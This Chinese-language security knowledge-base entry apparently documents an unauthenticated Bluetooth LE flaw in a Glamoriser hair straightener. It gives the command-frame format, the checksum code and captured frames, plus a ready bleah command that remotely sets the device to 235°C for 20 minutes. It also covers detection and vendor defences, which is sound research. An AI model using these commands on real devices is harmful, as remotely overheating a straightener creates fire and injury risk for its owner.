---
id: iot-protocol-ble-glamoriser-hair-straightener-unauth-temp-control
title: BLE 智能直发器 Glamoriser 无认证温度控制：APK 逆向得 BLE UUID 与 8 字节命令帧（54 45 + 温度上下限/设定值/锁标志/定时 + 字节和取负校验），bleah 直写 TX 特征设最高 235°C 与 20 分钟定时
type: scenario
domain: iot
path: iot/protocol
technique: ble-glamoriser-straightener-unauth-command-frame
tags:
- iot
- ble
- gatt
- bluetooth
- android
- apk-reverse
- checksum
- unauth
- physical-safety
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1291
  verified_at: '2026-12-15T06:08:08+08:00'
  notes: '已对照原文与全部15张图片核对：图07 bleah 枚举（Bluetooth Styler f0:13:c3:00:4b:8c、service …c3b7、handle 0015 WRITE …c3ba、0012 NOTIFY …c3b8、Peripheral Privacy Flag）；图09 UUID 常量；图10 sendMessage；图11 CmdInfo.toBytes（HEAD 84,69 + 5 字段 + CheckSum 共 8 字节）；图12 字段表 54,45 / EB / 50 / 50 / 00 / 05 / 70；图13 CheckSum 取负逻辑；图14 Log.txt；图15 Java 脚本输出 Calculated: 5445EB50EB0014C6 均与卡片一致。修正一处算术笔误：200°C 档 5 个数据字节之和应为 0x208=520（原文卡片写成含 HEAD 的 673，-673&0xFF 也不等于 0xF8），已改为 520 → -520&0xFF=0xF8；235°C/20min 例 sum 570 → 0xC6 正确。非组件类无 affected_versions（已 clear）。'
url: /docs/iot/protocol/iot-protocol-ble-glamoriser-hair-straightener-unauth-temp-control/
draft: false
kb_aliases:
- Glamoriser 直发器
- Bluetooth Styler
- BLE 智能直发器
- com.fenda.diva
- BLE 设备命令构造
- bleah 写 GATT 特征
---

## 一句话结论

Glamoriser 蓝牙直发器（BLE 名 "Bluetooth Styler"，MAC f0:13:c3:00:4b:8c，App `com.fenda.diva`）的 BLE 控制没有任何认证：APK 未混淆，反编译可得 UUID 常量与 `CmdInfo`/`CheckSum` 类。控制帧 8 字节 = `HEAD 0x54 0x45` + 温度上限 + 温度下限 + 设定温度 + lockFlag + 关机倒计时 + 校验字节（对 5 个数据字节求和取负 mod 256，即 `(-sum) & 0xFF`）。用 bleah 向 TX 特征 `0783b03e-8535-b5a0-7140-a304f013c3ba` 写 `0x5445EB50EB0014C6` 即把设备设为 235°C / 20 分钟；只要手机 App 处于打开连接状态，蓝牙范围内的第三方即可直接发命令改写温度与定时（设备最高允许 235°C，已超过纸张燃点 233°C）。

## 原理

- **目标与 App**：直发器通过 BLE 连手机 App（Google Play `com.fenda.diva`）；APK 基本未混淆，可反编译出 BLE 常量与协议类。App 把 BLE 收发明文写进 `/sdcard/bes/logdata/Log.txt`（`READY TO SEND DATA IS = 54,45,eb,50,50,00,05,70`、`onReceive 54,45,f8` 等），可直接用来对照抓包。
- **BLE UUID（代码常量）**：
  - `BES_DATA_SERVICE_UUID = 0783b03e-8535-b5a0-7140-a304f013c3b7`
  - `BES_DATA_CHARACTERISTIC_TX_UUID = 0783b03e-8535-b5a0-7140-a304f013c3ba`（bleah 枚举：handle 0x0015，WRITE——下发命令）
  - `BES_DATA_CHARACTERISTIC_RX_UUID = 0783b03e-8535-b5a0-7140-a304f013c3b8`（handle 0x0012，NOTIFY——回执）
  - `BES_DATA_DESCRIPTOR_UUID = 00002902-0000-1000-8000-00805f9b34fb`（CCCD）
  - 枚举中 "Peripheral Privacy Flag" 默认关闭，原文做法是先设为 WRITE 再转写 0x0015。
- **命令帧格式**（`CmdInfo.toBytes()`，共 8 字节）：`HEAD{0x54,0x45} | TempUpperLimit | TempLowerLimit | TempretureSetValue | lockFlag | shutDownTime | CheckSum`。原文抓到的 5 分钟档：80°C `54 45 eb 50 50 00 05 70`、90°C `…5a…66`、100°C `…64…5c`、150°C `…96…2a`、200°C `…c8…f8`——上限恒 0xEB(235)、下限恒 0x50(80)、lockFlag=0、shutDownTime=0x05（5 分钟）。
- **校验算法**（`CheckSum.getCheckSum`）：把数据字节逐个 `& 255` 累加得 n3；若 `n3 > 255` 则 `n3 ^= -1; n2 = n3 + 1;`（即 -n3），返回 `(byte)(n2 & 255)`。等价于 `checksum = (-sum) & 0xFF`（sum = 5 个数据字节之和）：200°C 档 5 个数据字节之和 0x208=520 → `-520 & 0xFF = 0xF8` 与抓包一致。作者用一段 Java 脚本复算 235°C/20min 帧，得到 `54 45 EB 50 EB 00 14 C6`（data sum 570 → `-570 & 0xFF = 0xC6`）。
- **发送方式**：bleah 写 TX 特征即可；原文日志显示设备会回 `54,45,f8` 之类的确认（onReceive）。
- **为什么可被第三方控制**：设备和手机间没有任何 BLE 验证/配对绑定（原文：只要应用处于开启状态，数据可以直接发送给设备）；命令只靠明文字节和校验，不含签名/nonce，离线就能算出任意温度的帧。
- **边界与危害**：设备温度不能超过 235°C，发送 >235°C 或 <50°C 的指令设备不工作（原文猜测是温度界线）；运行时间不得超过 20 分钟。最高 235°C 高于纸张燃点 233°C/451°F，直发器本身是常见火灾源（原文引英国消防调查：直发器造成多达 65 万起房屋火灾）——可被用来远程设定高温+定时，形成物理安全/纵火风险。
- **同篇 App 侧附带问题**：`assets/api_key.txt` 是 Alexa/AWS 的 JWT API key（`clientId`/`appFamilyId`/`apiKey=com.bes.alexa`/`appId` 等明文）；AndroidManifest 里 `allowBackup="true"`；BLE 数据明文写日志。

## 触发条件

- 目标 Glamoriser（BES 方案）BLE 直发器开机、处于可连接状态。
- 手机 App 已打开并保持连接（原文：只要应用处于开启状态，数据可直接发送给设备）。
- 攻击者在 BLE 范围内，有 bleah + BT4 dongle（或手机 BLE 调试工具）。
- 已知 8 字节命令格式与校验（从 APK 逆向或 BLE 抓包/日志得出）。

## 利用步骤

1. 反编译 APK（未混淆）：翻 `Constants`/`CmdInfo`/`CheckSum` 类，拿到 `BES_DATA_*_UUID` 常量与 8 字节命令布局。
2. 用 BT4 dongle + bleah 扫描枚举 GATT：定位 0783b03e-… 服务；TX=…c3ba（WRITE, handle 0x0015）、RX=…c3b8（NOTIFY, handle 0x0012）；必要时先把 Peripheral Privacy Flag 设 WRITE。
3. 查看 `/sdcard/bes/logdata/Log.txt` 或抓 BLE 包，读出 App 发的帧（`READY TO SEND DATA IS = 54,45,eb,50,50,00,05,70` 等）确认字段与校验。
4. 构造目标帧：`54 45 | 上限 EB | 下限 50 | 设定温度(°C 十六进制) | lockFlag 00 | shutDownTime | checksum=(-sum)&0xFF`。
5. 用 bleah 写 TX 特征：`bleah -b "f0:13:c3:00:4b:8c" -u "0783b03e-8535-b5a0-7140-a304f013c3ba" -d "0x5445EB50EB0014C6"`（235°C、20 分钟）。
6. 设备回 `54,45,f8` 等确认帧；观察设备按设定升温与定时。

## PoC

```text
54,45,eb,50,50,00,05,70   5 min 80°C
54,45,eb,50,5a,00,05,66   5 min 90°C
54,45,eb,50,64,00,05,5c   5 min 100°C
54,45,eb,50,96,00,05,2a   5 min 150°C
54,45,eb,50,c8,00,05,f8   5 min 200°C
54,45,eb,50,eb,00,14,c6   20 min 235°C  (0x5445EB50EB0014C6)
```

```bash
bleah -b "f0:13:c3:00:4b:8c" -u "0783b03e-8535-b5a0-7140-a304f013c3ba" -d "0x5445EB50EB0014C6"
```

校验复算（原文 `CheckSum.getCheckSum`：sum>255 时 `n3 ^= -1; n2 = n3 + 1` 即 `-sum`，再 `& 0xff`；正常帧固定含 0xEB+0x50=315，sum 必 >255，所以实际等价 `(-sum) & 0xFF`；原文若 sum ≤ 255 则直接返回 `sum & 0xff`）：

```java
int sum = 0;
for (byte b : data5) sum += b & 255;     // HEAD 后 5 个字段（上限/下限/设定值/lockFlag/shutDownTime）
int checksum = (sum > 255 ? (-sum) : sum) & 0xff;
```

## 变体与关联

- 关联：[[iot-protocol-ble-smart-bulb-att-write-replay]]（BLE GATT ATT Write 逆向/重放控制开关）、[[iot-protocol-ble-android-hci-btsnoop-capture]]、[[iot-protocol-ble-ota-nrf-sniffer-capture]]、[[mobile-android-allowbackup-adb-backup-restore-account-takeover]]。
- 变体：不逆向 APK 时可直接从 App 日志/BLE 抓包重放并改温度字节（校验只是字节和取负，离线可复算任意帧）。
- 边界：设备拒绝 >235°C 或 <50°C 的设定、定时上限 20 分钟；原文称需要 App 处于打开连接状态才能写入成功。

## 检测与防御

- 厂商防御：BLE 控制通道做认证/配对绑定（LE Secure Connections 绑定 + 挑战响应），命令帧加随机数/HMAC，温度上限在固件侧锁死；不要把 API key 放进 assets，关闭 `allowBackup`，日志不记录明文 BLE 帧。
- 检测：BLE 空口出现非绑定设备向 TX 特征写入以 `54 45` 开头的 8 字节帧；设备温度/定时被非 App 来源修改的日志。
- 用户侧：不使用时断电，不要让 App 长期保持连接。
